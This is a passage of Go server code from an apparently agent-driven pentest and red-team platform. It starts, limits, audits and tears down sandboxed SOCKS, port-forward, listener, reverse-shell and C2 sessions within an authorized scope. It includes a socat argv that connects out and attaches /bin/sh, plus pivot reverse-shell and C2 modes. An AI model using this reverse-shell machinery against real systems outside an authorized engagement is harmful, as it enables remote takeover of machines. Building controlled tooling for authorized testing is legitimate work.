package server

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/agent"
	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/egress"
	"github.com/Autumn-27/artex/redteam"
	"github.com/Autumn-27/artex/sandbox"
)

type networkSessionRequest struct {
	Kind       string `json:"kind"`
	Tool       string `json:"tool"`
	TargetHost string `json:"target_host,omitempty"`
	TargetPort int    `json:"target_port,omitempty"`
	LocalPort  int    `json:"local_port,omitempty"`
	TTLSeconds int    `json:"ttl_sec,omitempty"`
}

type networkSessionHTTPError struct {
	code int
	msg  string
}

func (e *networkSessionHTTPError) Error() string { return e.msg }

func nsErr(code int, msg string) error { return &networkSessionHTTPError{code: code, msg: msg} }

func isValidNetworkSessionKind(kind string) bool {
	switch kind {
	case "socks", "port_forward", "listener", "reverse_shell", "c2":
		return true
	}
	return false
}

func networkSessionNeedsTarget(kind string) bool {
	switch kind {
	case "port_forward", "reverse_shell", "c2":
		return true
	}
	return false
}

func networkSessionUsesLocalPort(kind string) bool {
	switch kind {
	case "socks", "port_forward", "listener":
		return true
	}
	return false
}

func defaultNetworkSessionTool(kind, tool string) (string, error) {
	tool = strings.ToLower(strings.TrimSpace(tool))
	if tool == "" {
		tool = "pivot"
	}
	switch kind {
	case "socks", "listener":
		if tool != "pivot" && tool != "socat" {
			return "", errors.New("unsupported tool for this session kind (use pivot or socat for listener; pivot for socks)")
		}
		if kind == "socks" && tool != "pivot" {
			return "", errors.New("socks sessions use the built-in pivot helper (tool=pivot)")
		}
	case "port_forward", "reverse_shell", "c2":
		if tool != "pivot" && tool != "socat" {
			return "", errors.New("unsupported tool for this session kind (use pivot or socat)")
		}
	}
	return tool, nil
}

// buildNetworkSessionArgv builds a fixed, shell-free argv for the managed
// session inside the rootless sandbox. No agent-supplied free-form args exist.
func buildNetworkSessionArgv(kind, tool, targetHost string, targetPort, localPort int) ([]string, error) {
	listen := fmt.Sprintf("127.0.0.1:%d", localPort)
	hostPort := func() string { return net.JoinHostPort(targetHost, strconv.Itoa(targetPort)) }
	switch kind {
	case "socks":
		if tool != "pivot" || localPort <= 0 {
			return nil, errors.New("invalid socks session parameters")
		}
		return []string{"/usr/local/bin/artex-pivot", "socks", "--listen", listen}, nil
	case "port_forward":
		if localPort <= 0 || targetHost == "" || targetPort <= 0 {
			return nil, errors.New("invalid port_forward parameters")
		}
		if tool == "socat" {
			return []string{
				"/usr/bin/socat",
				fmt.Sprintf("TCP-LISTEN:%d,bind=127.0.0.1,reuseaddr,fork", localPort),
				"TCP:" + hostPort(),
			}, nil
		}
		return []string{"/usr/local/bin/artex-pivot", "port-forward", "--listen", listen, "--target", hostPort()}, nil
	case "listener":
		if localPort <= 0 {
			return nil, errors.New("invalid listener parameters")
		}
		if tool == "socat" {
			return []string{
				"/usr/bin/socat",
				fmt.Sprintf("TCP-LISTEN:%d,bind=127.0.0.1,reuseaddr,fork", localPort),
				"EXEC:/bin/cat,stderr",
			}, nil
		}
		return []string{"/usr/local/bin/artex-pivot", "listener", "--listen", listen}, nil
	case "reverse_shell", "c2":
		if targetHost == "" || targetPort <= 0 {
			return nil, errors.New("invalid reverse shell/C2 target")
		}
		if tool == "socat" {
			return []string{
				"/usr/bin/socat",
				"TCP:" + hostPort(),
				"EXEC:/bin/sh,stderr",
			}, nil
		}
		mode := "reverse-shell"
		if kind == "c2" {
			mode = "c2"
		}
		return []string{"/usr/local/bin/artex-pivot", mode, "--connect", hostPort()}, nil
	default:
		return nil, errors.New("unsupported network session kind")
	}
}

func clampNetworkSessionTTL(requested int, maxTTL int, windowEnd string, now time.Time) (time.Duration, error) {
	if maxTTL <= 0 {
		maxTTL = 3600
	}
	if requested == 0 {
		requested = 600
	}
	if requested < 30 {
		return 0, errors.New("ttl_sec must be >= 30")
	}
	if requested > maxTTL {
		requested = maxTTL
	}
	ttl := time.Duration(requested) * time.Second
	if strings.TrimSpace(windowEnd) != "" {
		end, err := time.Parse(time.RFC3339, strings.TrimSpace(windowEnd))
		if err != nil {
			return 0, errors.New("invalid policy window end (fail-closed)")
		}
		remaining := end.Sub(now)
		if remaining <= 0 {
			return 0, errors.New("authorized window has ended")
		}
		if remaining < 30*time.Second {
			return 0, errors.New("authorized window ends too soon (fail-closed)")
		}
		if ttl > remaining {
			ttl = remaining.Truncate(time.Second)
		}
	}
	if ttl < 30*time.Second {
		return 0, errors.New("effective network session TTL too short (fail-closed)")
	}
	return ttl, nil
}

func (s *Server) rememberNetworkSessionToken(runID, token string) {
	if s == nil || runID == "" || token == "" {
		return
	}
	s.netSessMu.Lock()
	if s.netSessTokens == nil {
		s.netSessTokens = map[string]string{}
	}
	s.netSessTokens[runID] = token
	s.netSessMu.Unlock()
}

func (s *Server) revokeNetworkSessionToken(runID string) {
	if s == nil || runID == "" {
		return
	}
	s.netSessMu.Lock()
	tok := s.netSessTokens[runID]
	delete(s.netSessTokens, runID)
	s.netSessMu.Unlock()
	if tok != "" && s.egressProxy != nil {
		s.egressProxy.RevokeToken(tok)
	}
}

func (s *Server) appendNetworkSessionAudit(ctx context.Context, sessionID *int64, taskID int64, actor, action, result, detail string) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return
	}
	if strings.TrimSpace(actor) == "" {
		actor = "admin"
	}
	err := s.m.pg.AppendNetworkSessionAudit(&db.NetworkSessionAudit{
		SessionID: sessionID, TaskID: taskID, Actor: actor, Action: action,
		Result: result, Detail: vaultAuditSanitize(detail),
	})
	if err != nil {
		log.Printf("[network-sessions] audit write failed (task=%d action=%s): %v", taskID, action, err)
	}
}

// startNetworkSessionInternal validates mode/capabilities/scope/RoE/window and
// starts one managed session in the rootless sandbox. Returns a session row.
func (s *Server) startNetworkSessionInternal(ctx context.Context, task *db.Task, req networkSessionRequest, actor string) (*db.NetworkSession, error) {
	if s == nil || s.m == nil || s.m.pg == nil || task == nil {
		return nil, nsErr(http.StatusServiceUnavailable, "database unavailable")
	}
	taskID := task.ID
	mode := task.EngagementMode
	if mode != db.EngagementModePentest && mode != db.EngagementModeRedteam {
		return nil, nsErr(http.StatusForbidden, "network sessions are only available in pentest/redteam engagements (bounty is proxy-only)")
	}
	if s.m.pg.GetBool(settingEgressKillSwitch, false) {
		return nil, nsErr(http.StatusForbidden, "egress kill switch is active")
	}
	if !s.capabilityFeatureEnabled(CapFeatureNetworkSessions, mode) {
		return nil, nsErr(http.StatusForbidden, "network_sessions capability is disabled for this mode")
	}
	if !s.capabilityFeatureEnabled(CapFeatureRawSockets, mode) {
		return nil, nsErr(http.StatusForbidden, "network sessions require the raw_sockets capability explicitly enabled for this mode/scope")
	}
	if s.sandboxClient == nil || strings.TrimSpace(s.sandboxSocket) == "" || strings.TrimSpace(s.sandboxGrantsDir) == "" {
		return nil, nsErr(http.StatusServiceUnavailable, "sandbox sidecar is not configured (fail-closed)")
	}
	if s.egressProxy == nil {
		return nil, nsErr(http.StatusServiceUnavailable, "egress proxy unavailable (fail-closed)")
	}

	kind := strings.ToLower(strings.TrimSpace(req.Kind))
	if !isValidNetworkSessionKind(kind) {
		return nil, nsErr(http.StatusBadRequest, "kind must be socks, port_forward, listener, reverse_shell or c2")
	}
	tool, terr := defaultNetworkSessionTool(kind, req.Tool)
	if terr != nil {
		return nil, nsErr(http.StatusBadRequest, terr.Error())
	}
	targetHost := strings.TrimSpace(req.TargetHost)
	targetPort := req.TargetPort
	localPort := req.LocalPort
	ttlReq := req.TTLSeconds
	if targetHost != req.TargetHost && req.TargetHost != "" {
		return nil, nsErr(http.StatusBadRequest, "invalid target_host")
	}
	if networkSessionNeedsTarget(kind) {
		if targetHost == "" || targetPort < 1 || targetPort > 65535 {
			return nil, nsErr(http.StatusBadRequest, "target_host and target_port (1..65535) are required for this kind")
		}
	} else if targetHost != "" || targetPort != 0 {
		return nil, nsErr(http.StatusBadRequest, "target_host/target_port are not used by this session kind")
	}
	if networkSessionUsesLocalPort(kind) {
		if localPort != 0 && (localPort < 1024 || localPort > 65535) {
			return nil, nsErr(http.StatusBadRequest, "local_port must be 0 (auto) or between 1024 and 65535")
		}
	} else if localPort != 0 {
		return nil, nsErr(http.StatusBadRequest, "local_port is not used by this session kind")
	}

	data, err := s.m.pg.LoadTaskEgressPolicy(taskID)
	if err != nil {
		return nil, nsErr(http.StatusInternalServerError, "failed to load task egress policy")
	}
	if data == nil {
		return nil, nsErr(http.StatusForbidden, "no campaign policy/scope available (fail-closed)")
	}
	pol := egress.BuildPolicy(data, s.egressResolver)
	if err := egress.CheckWindow(pol.Window, time.Now().UTC()); err != nil {
		return nil, nsErr(http.StatusForbidden, err.Error())
	}
	if networkSessionNeedsTarget(kind) {
		host, herr := normalizeToolchainHost(targetHost, false)
		if herr != nil {
			return nil, nsErr(http.StatusBadRequest, "invalid target_host")
		}
		if serr := s.checkDirectToolchainHost(ctx, pol, mode, host, "", ""); serr != nil {
			return nil, nsErr(http.StatusForbidden, serr.Error())
		}
		targetHost = host
	}
	maxTTL := s.capabilityLimitInt(CapLimitNetworkSessionMaxTTL, mode)
	ttl, terr := clampNetworkSessionTTL(ttlReq, maxTTL, pol.Window.EndAt, time.Now().UTC())
	if terr != nil {
		return nil, nsErr(http.StatusBadRequest, terr.Error())
	}
	maxActive := s.capabilityLimitInt(CapLimitNetworkSessionMaxActive, mode)
	if maxActive <= 0 {
		maxActive = 8
	}
	activeCount, cerr := s.m.pg.CountTaskActiveNetworkSessions(taskID)
	if cerr != nil {
		return nil, nsErr(http.StatusInternalServerError, "failed to count active network sessions")
	}
	if activeCount >= maxActive {
		return nil, nsErr(http.StatusTooManyRequests, "network session limit reached for this task (max "+strconv.Itoa(maxActive)+")")
	}

	// Direct raw egress to the authorized scope (minus exclusions/no_touch).
	// Target-specific kinds require at least one resolved CIDR; listener/socks
	// may be local-only but still get the scope CIDRs when available.
	var directCIDRs []string
	if data != nil {
		cidrs, derr := egress.DirectScopeCIDRs(ctx, data, s.egressResolver, 512)
		if derr != nil {
			return nil, nsErr(http.StatusForbidden, derr.Error())
		}
		directCIDRs = cidrs
	}
	if kind != "listener" && len(directCIDRs) == 0 {
		return nil, nsErr(http.StatusForbidden, "scope resolves to no direct CIDRs for raw network session (fail-closed)")
	}

	// Allocate local port (when used) and create the DB row under the mutex so
	// concurrent auto-port allocations cannot collide in the shared sidecar
	// network namespace.
	s.netSessMu.Lock()
	if networkSessionUsesLocalPort(kind) {
		if localPort == 0 {
			picked := 0
			for cand := 20000; cand <= 60000; cand++ {
				inUse, uerr := s.m.pg.NetworkSessionLocalPortInUse(cand)
				if uerr != nil {
					s.netSessMu.Unlock()
					return nil, nsErr(http.StatusInternalServerError, "failed to check local port availability")
				}
				if !inUse {
					picked = cand
					break
				}
			}
			if picked == 0 {
				s.netSessMu.Unlock()
				return nil, nsErr(http.StatusServiceUnavailable, "no free local port available")
			}
			localPort = picked
		} else {
			inUse, uerr := s.m.pg.NetworkSessionLocalPortInUse(localPort)
			if uerr != nil {
				s.netSessMu.Unlock()
				return nil, nsErr(http.StatusInternalServerError, "failed to check local port availability")
			}
			if inUse {
				s.netSessMu.Unlock()
				return nil, nsErr(http.StatusConflict, "local_port is already used by an active network session")
			}
		}
	}
	// Re-check the per-task active limit under the allocation lock so two
	// concurrent start requests cannot both pass the earlier count.
	if cur, cerr := s.m.pg.CountTaskActiveNetworkSessions(taskID); cerr == nil && cur >= maxActive {
		s.netSessMu.Unlock()
		return nil, nsErr(http.StatusTooManyRequests, "network session limit reached for this task (max "+strconv.Itoa(maxActive)+")")
	}
	argv, aerr := buildNetworkSessionArgv(kind, tool, targetHost, targetPort, localPort)
	if aerr != nil {
		s.netSessMu.Unlock()
		return nil, nsErr(http.StatusBadRequest, aerr.Error())
	}
	runID, rerr := randomRunID()
	if rerr != nil {
		s.netSessMu.Unlock()
		return nil, nsErr(http.StatusInternalServerError, "failed to allocate run id")
	}
	now := time.Now().UTC()
	expiresAt := now.Add(ttl)
	params := map[string]any{
		"kind": kind, "tool": tool, "local_port": localPort,
		"target_host": targetHost, "target_port": targetPort,
		"direct_cidrs_count": len(directCIDRs),
	}
	row, derr := s.m.pg.CreateNetworkSession(&db.NetworkSession{
		TaskID: taskID, Kind: kind, Tool: tool, TargetHost: targetHost,
		TargetPort: targetPort, LocalPort: localPort, Params: params,
		RunID: runID, Status: "starting", ExpiresAt: expiresAt,
	})
	s.netSessMu.Unlock()
	if derr != nil {
		return nil, nsErr(http.StatusInternalServerError, "failed to create network session record")
	}

	proxyToken, terr := s.egressProxy.IssueToken(taskID, ttl+2*time.Minute)
	if terr != nil {
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "failed to issue egress credential")
		return nil, nsErr(http.StatusInternalServerError, "failed to issue egress credential")
	}
	s.rememberNetworkSessionToken(runID, proxyToken)
	caPEM, caErr := os.ReadFile(s.egressProxy.CAFile())
	if caErr != nil || len(caPEM) == 0 {
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "egress proxy CA unavailable")
		return nil, nsErr(http.StatusInternalServerError, "egress proxy CA unavailable")
	}
	grantTTL := 5 * time.Minute
	if ttl < grantTTL {
		grantTTL = ttl
	}
	grantPath := filepath.Join(s.sandboxGrantsDir, runID+".json")
	if werr := writeSandboxGrant(grantPath, sandbox.Grant{
		RunID: runID, TaskID: taskID, ProxyToken: proxyToken,
		CAPEM: string(caPEM), ExpiresAt: time.Now().Add(grantTTL).Unix(),
	}); werr != nil {
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "failed to write sandbox grant")
		return nil, nsErr(http.StatusInternalServerError, "failed to write sandbox grant")
	}

	workspaceDir := filepath.Join(s.m.dir, "tasks", strconv.FormatInt(taskID, 10))
	if s.m.dir == "" {
		_ = os.Remove(grantPath)
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "data dir unavailable")
		return nil, nsErr(http.StatusInternalServerError, "data dir unavailable")
	}
	if mkErr := os.MkdirAll(workspaceDir, 0o700); mkErr != nil {
		_ = os.Remove(grantPath)
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "workspace unavailable")
		return nil, nsErr(http.StatusInternalServerError, "task workspace unavailable")
	}

	cctx, cancel := context.WithTimeout(ctx, 20*time.Second)
	startResp, serr := s.sandboxClient.StartSession(cctx, sandbox.SessionStartRequest{
		RunID: runID, Command: argv, WorkingDir: workspaceDir,
		TimeoutMS: int(ttl / time.Millisecond), DirectCIDRs: directCIDRs,
	})
	cancel()
	_ = os.Remove(grantPath)
	if serr != nil {
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "sandbox session start failed")
		s.appendNetworkSessionAudit(ctx, &row.ID, taskID, actor, "start", "failed", "sandbox session start failed")
		return nil, nsErr(http.StatusBadGateway, "sandbox session start failed")
	}
	activated, aerr2 := s.m.pg.ActivateNetworkSession(row.ID, startResp.SessionID)
	if aerr2 != nil || activated == nil {
		_ = s.sandboxClient.CancelSession(context.Background(), startResp.SessionID)
		s.revokeNetworkSessionToken(runID)
		_, _ = s.m.pg.CloseNetworkSession(row.ID, "failed", "failed to activate session record")
		return nil, nsErr(http.StatusInternalServerError, "failed to activate network session")
	}
	row = activated

	// Redteam integration: pivot graph node + automatic cleanup item. Failures
	// are logged/audited but never silently hide the active session.
	if mode == db.EngagementModeRedteam {
		nodeID, cleanupID := s.attachNetworkSessionRedteam(ctx, row)
		if nodeID != nil || cleanupID != nil {
			_ = s.m.pg.SetNetworkSessionLinks(row.ID, nodeID, cleanupID)
			if refreshed, rerr := s.m.pg.GetNetworkSessionByID(row.ID); rerr == nil && refreshed != nil {
				row = refreshed
			}
		}
	}
	s.appendNetworkSessionAudit(ctx, &row.ID, taskID, actor, "start", "ok",
		"kind="+kind+" tool="+tool+" local_port="+strconv.Itoa(localPort)+" expires_at="+expiresAt.Format(time.RFC3339))
	return row, nil
}

func (s *Server) attachNetworkSessionRedteam(ctx context.Context, row *db.NetworkSession) (nodeID *int64, cleanupID *int64) {
	if s == nil || row == nil || s.m == nil || s.m.pg == nil {
		return nil, nil
	}
	label := fmt.Sprintf("network session #%d: %s/%s 127.0.0.1:%d", row.ID, row.Kind, row.Tool, row.LocalPort)
	if row.TargetHost != "" && row.TargetPort > 0 {
		label += fmt.Sprintf(" -> %s", net.JoinHostPort(row.TargetHost, strconv.Itoa(row.TargetPort)))
	}
	if len(label) > 200 {
		label = label[:200]
	}
	label = redteam.RedactSecrets(label)
	attrs := map[string]any{
		"pivot_id": row.ID, "kind": row.Kind, "tool": row.Tool,
		"local_port": row.LocalPort, "target_host": row.TargetHost, "target_port": row.TargetPort,
	}
	if err := redteam.ValidateGraphNode("pivot", label, "high", "", attrs); err == nil {
		if n, nerr := s.m.pg.AddRedTeamNode(&db.RedTeamNode{
			TaskID: row.TaskID, Kind: "pivot", Label: label, Confidence: "high", SecretRef: "", Attributes: attrs,
		}); nerr == nil && n != nil {
			id := n.ID
			nodeID = &id
		} else if nerr != nil {
			log.Printf("[network-sessions] redteam pivot node failed: %v", nerr)
		}
	} else {
		log.Printf("[network-sessions] redteam pivot node validation failed: %v", err)
	}
	action := fmt.Sprintf("Encerrar sessão de rede gerenciada #%d (%s/%s em 127.0.0.1:%d)", row.ID, row.Kind, row.Tool, row.LocalPort)
	target := fmt.Sprintf("127.0.0.1:%d", row.LocalPort)
	if row.TargetHost != "" && row.TargetPort > 0 {
		target = net.JoinHostPort(row.TargetHost, strconv.Itoa(row.TargetPort))
	}
	if len(action) > 300 {
		action = action[:300]
	}
	note := fmt.Sprintf("criada automaticamente pela sessão #%d; expira em %s", row.ID, row.ExpiresAt.UTC().Format(time.RFC3339))
	if err := redteam.ValidateCleanup(action, target, "pending", note); err == nil {
		if c, cerr := s.m.pg.AddRedTeamCleanupItem(&db.RedTeamCleanupItem{
			TaskID: row.TaskID, Action: action, Target: target, Status: "pending", Note: note,
		}); cerr == nil && c != nil {
			id := c.ID
			cleanupID = &id
		} else if cerr != nil {
			log.Printf("[network-sessions] redteam cleanup item failed: %v", cerr)
		}
	} else {
		log.Printf("[network-sessions] redteam cleanup validation failed: %v", err)
	}
	_ = ctx
	return nodeID, cleanupID
}

func (s *Server) verifyNetworkSessionCleanup(row *db.NetworkSession, outcome string) {
	if s == nil || row == nil || s.m == nil || s.m.pg == nil || row.CleanupID == nil {
		return
	}
	item, err := s.m.pg.GetRedTeamCleanupItem(row.TaskID, *row.CleanupID)
	if err != nil || item == nil || item.Status == "verified" {
		return
	}
	item.Status = "verified"
	note := strings.TrimSpace(item.Note)
	appendNote := fmt.Sprintf(" | sessão #%d %s", row.ID, outcome)
	if rs, ra := []rune(note), []rune(appendNote); len(rs)+len(ra) > 800 {
		keep := 800 - len(ra)
		if keep < 0 {
			keep = 0
		}
		note = string(rs[:keep])
	}
	item.Note = strings.TrimSpace(note + appendNote)
	if err := s.m.pg.UpdateRedTeamCleanupItem(item); err != nil {
		log.Printf("[network-sessions] cleanup verification failed (session=%d cleanup=%d): %v", row.ID, *row.CleanupID, err)
	}
}

func (s *Server) cancelNetworkSessionRunner(row *db.NetworkSession) string {
	if row == nil || strings.TrimSpace(row.RunnerSessionID) == "" || s.sandboxClient == nil || strings.TrimSpace(s.sandboxSocket) == "" {
		return ""
	}
	cctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	if err := s.sandboxClient.CancelSession(cctx, row.RunnerSessionID); err != nil {
		msg := err.Error()
		if strings.Contains(msg, "HTTP 404") || strings.Contains(msg, "HTTP 410") {
			// Session already finished/absent in the runner (e.g. after runner
			// restart or timer expiry); treat as cleaned up.
			return ""
		}
		log.Printf("[network-sessions] cancel runner session %d failed: %v", row.ID, err)
		return "runner cancel error"
	}
	return ""
}

// closeNetworkSessionRecord cancels the runner session and closes/verifies the
// record only after cancellation is confirmed. On cancel failure the row stays
// active and the cleanup item stays pending for retry/list reconciliation.
func (s *Server) closeNetworkSessionRecord(ctx context.Context, row *db.NetworkSession, status, reason, actor, action string) (*db.NetworkSession, error) {
	if row == nil || s == nil || s.m == nil || s.m.pg == nil {
		return row, errors.New("network session unavailable")
	}
	if cancelErr := s.cancelNetworkSessionRunner(row); cancelErr != "" {
		s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, actor, action, "failed",
			"reason="+reason+" cancel_error="+cancelErr+"; session remains active for retry")
		return row, errors.New("runner cancel not confirmed")
	}
	updated, err := s.m.pg.CloseNetworkSession(row.ID, status, reason)
	if err != nil {
		log.Printf("[network-sessions] close record %d failed: %v", row.ID, err)
		return row, err
	}
	if updated == nil {
		updated = row
	}
	s.revokeNetworkSessionToken(row.RunID)
	s.verifyNetworkSessionCleanup(updated, status)
	s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, actor, action, "ok",
		"status="+status+" reason="+reason)
	return updated, nil
}

func (s *Server) stopNetworkSessionInternal(ctx context.Context, taskID, id int64, actor string) (*db.NetworkSession, error) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return nil, nsErr(http.StatusServiceUnavailable, "database unavailable")
	}
	row, err := s.m.pg.GetNetworkSession(taskID, id)
	if err != nil {
		return nil, nsErr(http.StatusInternalServerError, "failed to load network session")
	}
	if row == nil {
		return nil, nsErr(http.StatusNotFound, "network session not found")
	}
	if row.Status == "closed" || row.Status == "expired" || row.Status == "failed" {
		return row, nil
	}
	// Cancel the runner process first; only mark the record closed and verify
	// cleanup after the runner confirmed the session is gone (or was already
	// absent, treated as cleaned by cancelNetworkSessionRunner).
	if cancelErr := s.cancelNetworkSessionRunner(row); cancelErr != "" {
		s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, actor, "stop", "failed", "runner cancel error; session remains active for retry")
		return nil, nsErr(http.StatusBadGateway, "runner cancel failed; network session remains active for retry")
	}
	updated, err := s.m.pg.CloseNetworkSession(row.ID, "closed", "stopped by operator")
	if err != nil {
		return nil, nsErr(http.StatusInternalServerError, "failed to close network session record")
	}
	if updated == nil {
		updated = row
	}
	s.revokeNetworkSessionToken(row.RunID)
	s.verifyNetworkSessionCleanup(updated, "closed")
	s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, actor, "stop", "ok", "status=closed reason=stopped by operator")
	return updated, nil
}

func (s *Server) reconcileExpiredNetworkSessions(ctx context.Context) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return
	}
	expired, err := s.m.pg.ListExpiredNetworkSessions(100)
	if err != nil {
		return
	}
	for _, row := range expired {
		if row == nil {
			continue
		}
		if cancelErr := s.cancelNetworkSessionRunner(row); cancelErr != "" {
			// Keep active/pending so the next reconcile can retry; the runner's
			// own TTL timer still enforces termination independently.
			s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "expire", "failed",
				"ttl expired but runner cancel not confirmed; pending retry")
			continue
		}
		updated, cerr := s.m.pg.CloseNetworkSession(row.ID, "expired", "ttl expired")
		if cerr != nil || updated == nil {
			continue
		}
		s.revokeNetworkSessionToken(row.RunID)
		s.verifyNetworkSessionCleanup(updated, "expired")
		s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "expire", "ok", "ttl expired")
	}
}

func (s *Server) reconcileRunnerNetworkSessions(ctx context.Context, taskID int64) {
	s.reconcileExpiredNetworkSessions(ctx)
	if s.sandboxClient == nil || strings.TrimSpace(s.sandboxSocket) == "" {
		return
	}
	cctx, cancel := context.WithTimeout(ctx, 5*time.Second)
	live, err := s.sandboxClient.ListSessions(cctx)
	cancel()
	if err != nil {
		return
	}
	present := map[string]bool{}
	presentRuns := map[string]string{}
	for _, info := range live {
		present[info.ID] = true
		if strings.TrimSpace(info.RunID) != "" {
			presentRuns[info.RunID] = info.ID
		}
	}
	rows, err := s.m.pg.ListNetworkSessions(taskID, true, 200)
	if err != nil {
		return
	}
	for _, row := range rows {
		if row == nil {
			continue
		}
		if strings.TrimSpace(row.RunnerSessionID) == "" {
			// The server may crash between StartSession and Activate; reconcile
			// the orphan by the run id returned in SessionInfo.RunID.
			liveSID, liveOK := presentRuns[row.RunID]
			if !liveOK {
				updated, cerr := s.m.pg.CloseNetworkSession(row.ID, "failed", "starting session absent in runner")
				if cerr != nil || updated == nil {
					continue
				}
				s.revokeNetworkSessionToken(row.RunID)
				s.verifyNetworkSessionCleanup(updated, "failed")
				s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "reconcile", "ok", "starting session absent in runner")
				continue
			}
			tmp := *row
			tmp.RunnerSessionID = liveSID
			if cancelErr := s.cancelNetworkSessionRunner(&tmp); cancelErr != "" {
				s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "reconcile", "failed", "orphan starting session cancel not confirmed; pending retry")
				continue
			}
			updated, cerr := s.m.pg.CloseNetworkSession(row.ID, "closed", "orphan starting session cancelled")
			if cerr != nil || updated == nil {
				continue
			}
			s.revokeNetworkSessionToken(row.RunID)
			s.verifyNetworkSessionCleanup(updated, "closed")
			s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "reconcile", "ok", "orphan starting session cancelled")
			continue
		}
		if present[row.RunnerSessionID] {
			continue
		}
		// The runner no longer has this session: close the record and verify
		// cleanup (processes/rules are already gone with the session/runner).
		updated, cerr := s.m.pg.CloseNetworkSession(row.ID, "closed", "runner session ended")
		if cerr != nil || updated == nil {
			continue
		}
		s.revokeNetworkSessionToken(row.RunID)
		s.verifyNetworkSessionCleanup(updated, "closed")
		s.appendNetworkSessionAudit(ctx, &row.ID, row.TaskID, "system", "reconcile", "ok", "runner session ended")
	}
}

// closeAllNetworkSessions closes every open session (kill switch/emergency
// stop). Best-effort per row; runner emergency stop has already cancelled runs.
func (s *Server) closeAllNetworkSessions(ctx context.Context, reason string) {
	if s == nil || s.m == nil || s.m.pg == nil {
		return
	}
	rows, err := s.m.pg.ListOpenNetworkSessions(500)
	if err != nil {
		log.Printf("[network-sessions] list open for %q failed: %v", reason, err)
		return
	}
	for _, row := range rows {
		if _, cerr := s.closeNetworkSessionRecord(ctx, row, "closed", reason, "system", "kill_switch"); cerr != nil {
			log.Printf("[network-sessions] close for %q failed (session=%d): %v", reason, row.ID, cerr)
		}
	}
}

func networkSessionToMap(row *db.NetworkSession) map[string]any {
	if row == nil {
		return nil
	}
	raw, err := json.Marshal(row)
	if err != nil {
		return nil
	}
	var out map[string]any
	if json.Unmarshal(raw, &out) != nil {
		return nil
	}
	return out
}

func writeNetworkSessionError(w http.ResponseWriter, err error) {
	var ns *networkSessionHTTPError
	if errors.As(err, &ns) {
		writeErr(w, ns.code, ns.msg)
		return
	}
	writeErr(w, http.StatusInternalServerError, err.Error())
}

func (s *Server) networkSessionTask(w http.ResponseWriter, r *http.Request) (*db.Task, int64, bool) {
	if s.m == nil || s.m.pg == nil {
		writeErr(w, http.StatusServiceUnavailable, "database unavailable")
		return nil, 0, false
	}
	id, ok := parsePositivePathID(w, r, "id")
	if !ok {
		return nil, 0, false
	}
	task, err := s.m.pg.GetTask(id)
	if err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return nil, 0, false
	}
	if task == nil {
		writeErr(w, http.StatusNotFound, "task not found")
		return nil, 0, false
	}
	return task, id, true
}

func (s *Server) networkSessionActor(r *http.Request) string {
	return s.vaultActor(r)
}

func (s *Server) listNetworkSessionsHandler(w http.ResponseWriter, r *http.Request) {
	task, _, ok := s.networkSessionTask(w, r)
	if !ok {
		return
	}
	s.reconcileRunnerNetworkSessions(r.Context(), task.ID)
	activeOnly := r.URL.Query().Get("active_only") == "true" || r.URL.Query().Get("active_only") == "1"
	limit := 50
	if raw := strings.TrimSpace(r.URL.Query().Get("limit")); raw != "" {
		v, err := strconv.Atoi(raw)
		if err != nil || v <= 0 || v > 200 {
			writeErr(w, http.StatusBadRequest, "limit must be between 1 and 200")
			return
		}
		limit = v
	}
	list, err := s.m.pg.ListNetworkSessions(task.ID, activeOnly, limit)
	if err != nil {
		writeErr(w, http.StatusInternalServerError, err.Error())
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"task_id": task.ID, "sessions": list, "count": len(list)})
}

func (s *Server) startNetworkSessionHandler(w http.ResponseWriter, r *http.Request) {
	task, _, ok := s.networkSessionTask(w, r)
	if !ok {
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 16<<10)
	var req networkSessionRequest
	if err := newJSONDecoder(r.Body, &req); err != nil {
		writeErr(w, http.StatusBadRequest, "invalid network session payload: "+err.Error())
		return
	}
	row, err := s.startNetworkSessionInternal(r.Context(), task, req, s.networkSessionActor(r))
	if err != nil {
		writeNetworkSessionError(w, err)
		return
	}
	writeJSON(w, http.StatusCreated, row)
}

func (s *Server) stopNetworkSessionHandler(w http.ResponseWriter, r *http.Request) {
	task, taskID, ok := s.networkSessionTask(w, r)
	if !ok {
		return
	}
	_ = task
	sid, ok := parsePositivePathID(w, r, "sid")
	if !ok {
		return
	}
	row, err := s.stopNetworkSessionInternal(r.Context(), taskID, sid, s.networkSessionActor(r))
	if err != nil {
		writeNetworkSessionError(w, err)
		return
	}
	writeJSON(w, http.StatusOK, row)
}

func (s *Server) listNetworkSessionAuditHandler(w http.ResponseWriter, r *http.Request) {
	task, _, ok := s.networkSessionTask(w, r)
	if !ok {
		return
	}
	var sessionID int64
	if raw := strings.TrimSpace(r.URL.Query().Get("session_id")); raw != "" {
		v, err := strconv.ParseInt(raw, 10, 64)
		if err != nil || v <= 0 {
			writeErr(w, http.StatusBadRequest, "invalid session_id")
			return
		}
		sessionID = v
	}
	limit := 200
